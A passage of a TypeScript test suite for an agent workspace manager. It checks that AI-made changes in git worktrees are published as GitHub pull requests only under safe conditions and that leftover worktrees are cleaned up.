      options.onText('Added a CI workflow.');
      return undefined;
    });
    const task = await createTaskOptions(manager);
    task.task = 'Add a CI workflow that runs the setup script';

    const result = await manager.runTask(task);

    expect(result.changedFiles).toContain('.github/workflows/ci.yml');
    await expect(manager.createPullRequest(result.id)).rejects.toThrow('GitHub Actions workflow');
  });

  it('rejects publishing when origin is not GitHub, before committing anything', async () => {
    const manager = new AgentWorkspaceManager(userDataPath);
    streamMock.mockImplementation(async (
      _settings: ProviderSettings,
      _key: string,
      _messages: RequestMessage[],
      options: StreamOptions,
      _tools: readonly FunctionDeclaration[],
      executeTool: AgentToolExecutor,
    ) => {
      await executeTool('write_file', { path: 'src/agent.ts', content: 'export const agent = true;\n' }, options.signal);
      options.onText('Added src/agent.ts.');
      return undefined;
    });
    const result = await manager.runTask(await createTaskOptions(manager));

    await expect(manager.createPullRequest(result.id)).rejects.toThrow('not a github.com remote');
    expect(git(workspaceOf(manager, result.id).path, 'log', '-1', '--format=%s')).toBe('Initial commit');
    expect(git(repositoryPath, 'log', '-1', '--format=%s')).toBe('Initial commit');
  });

  it('checks GitHub CLI authentication before committing the reviewed change', async () => {
    git(repositoryPath, 'remote', 'set-url', 'origin', 'https://github.com/example/source.git');
    const bin = join(tempRoot, 'bin');
    await mkdir(bin, { recursive: true });
    await writeFile(join(bin, 'gh'), '#!/bin/sh\necho "not logged in" >&2\nexit 1\n');
    await chmod(join(bin, 'gh'), 0o755);
    const pathBefore = process.env.PATH;
    process.env.PATH = `${bin}:${pathBefore}`;
    try {
      const manager = new AgentWorkspaceManager(userDataPath);
      streamMock.mockImplementation(async (
        _settings: ProviderSettings,
        _key: string,
        _messages: RequestMessage[],
        options: StreamOptions,
        _tools: readonly FunctionDeclaration[],
        executeTool: AgentToolExecutor,
      ) => {
        await executeTool('write_file', { path: 'src/agent.ts', content: 'export const agent = true;\n' }, options.signal);
        options.onText('Added src/agent.ts.');
        return undefined;
      });
      const result = await manager.runTask(await createTaskOptions(manager));

      await expect(manager.createPullRequest(result.id)).rejects.toThrow();
      expect(git(workspaceOf(manager, result.id).path, 'log', '-1', '--format=%s')).toBe('Initial commit');
      expect(git(workspaceOf(manager, result.id).path, 'diff', '--cached', '--name-only')).toBe('');
    } finally {
      process.env.PATH = pathBefore;
    }
  });

  it.skipIf(process.platform === 'win32')('publishes only the agent branch and opens the pull request with head and base', async () => {
    git(repositoryPath, 'remote', 'set-url', 'origin', 'https://github.com/example/source.git');
    // Keep the fetch URL honest for the GitHub check while the push lands in the local bare repository.
    git(repositoryPath, 'remote', 'set-url', '--push', 'origin', originPath);
    const mainBefore = git(repositoryPath, 'rev-parse', 'main');
    const argsFile = join(tempRoot, 'gh-args.txt');
    process.env.GH_ARGS_FILE = argsFile;
    const bin = join(tempRoot, 'bin');
    await mkdir(bin, { recursive: true });
    await writeFile(join(bin, 'gh'), [
      '#!/bin/sh',
      '{ printf "%s\\n" "$*" | tr "\\n" " "; echo; } >> "$GH_ARGS_FILE"',
      'if [ "$1" = "pr" ] && [ "$2" = "create" ]; then',
      '  echo "https://github.com/example/source/pull/7"',
      'fi',
      'exit 0',
      '',
    ].join('\n'));
    await chmod(join(bin, 'gh'), 0o755);
    const pathBefore = process.env.PATH;
    process.env.PATH = `${bin}:${pathBefore}`;
    try {
      const manager = new AgentWorkspaceManager(userDataPath);
      streamMock.mockImplementation(async (
        _settings: ProviderSettings,
        _key: string,
        _messages: RequestMessage[],
        options: StreamOptions,
        _tools: readonly FunctionDeclaration[],
        executeTool: AgentToolExecutor,
      ) => {
        await executeTool('write_file', { path: 'src/agent.ts', content: 'export const agent = true;\n' }, options.signal);
        options.onText('Added src/agent.ts.');
        return undefined;
      });
      const task = await createTaskOptions(manager);
      task.task = 'Add src/agent.ts';
      task.message = { role: 'user', content: task.task };
      const result = await manager.runTask(task);
      // Unrelated work appearing in the checkout after the workspace started must never be published.
      await writeFile(join(repositoryPath, 'private-notes.txt'), 'private draft\n');
      // Neither must generated files inside the worktree.
      await mkdir(join(workspaceOf(manager, result.id).path, 'node_modules', 'junk'), { recursive: true });
      await writeFile(join(workspaceOf(manager, result.id).path, 'node_modules', 'junk', 'index.js'), 'module.exports = 0;\n');

      const pullRequest = await manager.createPullRequest(result.id);

      expect(pullRequest).toEqual({
        number: 7, url: 'https://github.com/example/source/pull/7', title: 'Add src/agent.ts',
      });
      const worktreePath = workspaceOf(manager, result.id).path;
      expect(git(worktreePath, 'log', '-1', '--format=%s')).toBe('Add src/agent.ts');
      expect(git(worktreePath, 'show', '--name-only', '--format=', 'HEAD').split('\n')).toEqual(['src/agent.ts']);
      const ghCalls = (await readFile(argsFile, 'utf8')).trim().split('\n');
      const createCall = ghCalls.find(call => call.startsWith('pr create'))!;
      expect(createCall).toContain(`--head ${result.branch}`);
      expect(createCall).toContain('--base main');
      // The user's branch is untouched locally and on the remote; only the agent branch was pushed.
      expect(git(repositoryPath, 'rev-parse', 'main')).toBe(mainBefore);
      expect(git(repositoryPath, 'log', '-1', '--format=%s')).toBe('Initial commit');
      expect(git(repositoryPath, 'branch', '--show-current')).toBe('main');
      expect(git(repositoryPath, 'status', '--porcelain')).toBe('?? private-notes.txt');
      expect(git(originPath, 'rev-parse', 'refs/heads/main')).toBe(mainBefore);
      expect(git(originPath, 'for-each-ref', '--format=%(refname)', 'refs/heads')).toContain(`refs/heads/${result.branch}`);
      expect(git(originPath, 'for-each-ref', '--format=%(refname)', 'refs/heads')).not.toContain('private-notes');
    } finally {
      process.env.PATH = pathBefore;
      delete process.env.GH_ARGS_FILE;
    }
  });

  it('cleans up a worktree and branch left behind by an earlier run', async () => {
    const manager = new AgentWorkspaceManager(userDataPath);
    streamMock.mockImplementation(async (
      _settings: ProviderSettings,
      _key: string,
      _messages: RequestMessage[],
      options: StreamOptions,
    ) => {
      options.onText('Inspected the repository.');
      return undefined;
    });
    const result = await manager.runTask(await createTaskOptions(manager));
    const worktreePath = workspaceOf(manager, result.id).path;
    expect(await worktreeEntries()).toEqual([result.id]);

    // A restarted app has no in-memory workspace, only the metadata the previous run left behind.
    const restarted = new AgentWorkspaceManager(userDataPath);
    await restarted.pruneStaleWorkspaces();

    await expect(readFile(join(worktreePath, 'package.json'), 'utf8')).rejects.toThrow();
    expect(git(repositoryPath, 'branch', '--list', result.branch)).toBe('');
    expect(await worktreeEntries()).toEqual([]);
    expect(await readdir(join(userDataPath, 'agent-workspaces'))).not.toContain(`${result.id}.json`);
  });
});
